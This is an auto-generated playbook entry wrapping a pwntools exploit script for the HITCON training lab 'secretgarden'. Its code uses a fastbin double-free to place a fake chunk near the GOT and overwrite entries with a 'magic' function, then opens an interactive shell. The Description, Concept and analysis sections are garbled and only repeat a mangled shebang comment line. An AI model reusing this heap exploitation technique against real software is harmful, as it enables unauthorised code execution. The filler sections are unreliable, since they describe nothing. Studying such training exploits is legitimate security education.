# lab12

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4463508B72BEF1DE`
> Repository: bash-c/HITCON-Training-Writeup
> Original path: LAB/lab12/solve.py
> Source: https://github.com/bash-c/HITCON-Training-Writeup/blob/8a3e329d2f8a5ad1e0947a80bdde90d79e71d873/LAB/lab12/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*- #  io = process("./secretgarden", {"LD_PRELOAD": "./libc-2.23.so"})

## Concept

!/usr/bin/env python -*- coding: utf-8 -*- #  io = process("./secretgarden", {"LD_PRELOAD": "./libc-2.23.so"})

## Objective

Use the documented lab12 script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- lab12
- miscellaneous
- Python

## Tools

python, pwntools, gdb

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- #  io = process("./secretgarden", {"LD_PRELOAD": "./libc-2.23.so"})

**Expected:** The script's inputs and assumptions match the target.

### exploitation: lab12

Run the documented lab12 script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
__Auther__ = 'M4x'

from pwn import *
context.log_level = "debug"
context.terminal = ["deepin-terminal", "-x", "sh", "-c"]

def DEBUG():
    raw_input("DEBUG: ")
    gdb.attach(io, "b *0x4009F2")

def Raise(length, name):
    io.sendlineafter(" : ", "1")
    io.sendlineafter(" :", str(length))
    io.sendafter(" :", name)
    io.sendlineafter(" :", "nb")

def remove(idx):
    io.sendlineafter(" : ", "3")
    io.sendlineafter(":", str(idx))

if __name__ == "__main__":
    #  io = process("./secretgarden", {"LD_PRELOAD": "./libc-2.23.so"})
    io = process("./secretgarden")

    Raise(0x50, "000") # 0
    Raise(0x50, "111") # 1

    remove(0) # 0
    #  pause()
    remove(1) # 1 -> 0
    remove(0) # 0 -> 1 -> 0

    magic = ELF("./secretgarden").sym["magic"]
    #  fakeChunk = 0x602028 + 2 - 8
    fakeChunk = 0x602000+2-8

    Raise(0x50, p64(fakeChunk)) # 0
    Raise(0x50, "111") # 1
    Raise(0x50, "000")
    #  DEBUG()
    #  payload = cyclic(8 - 2) + p64(magic) * 8
    payload = cyclic(8 + 8 - 2) + p64(magic) * 2
    Raise(0x50, payload)

    io.interactive()
    io.close()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `bash-c/HITCON-Training-Writeup`
- Path: `LAB/lab12/solve.py`
- Commit: `8a3e329d2f8a5ad1e0947a80bdde90d79e71d873`
- URL: https://github.com/bash-c/HITCON-Training-Writeup/blob/8a3e329d2f8a5ad1e0947a80bdde90d79e71d873/LAB/lab12/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
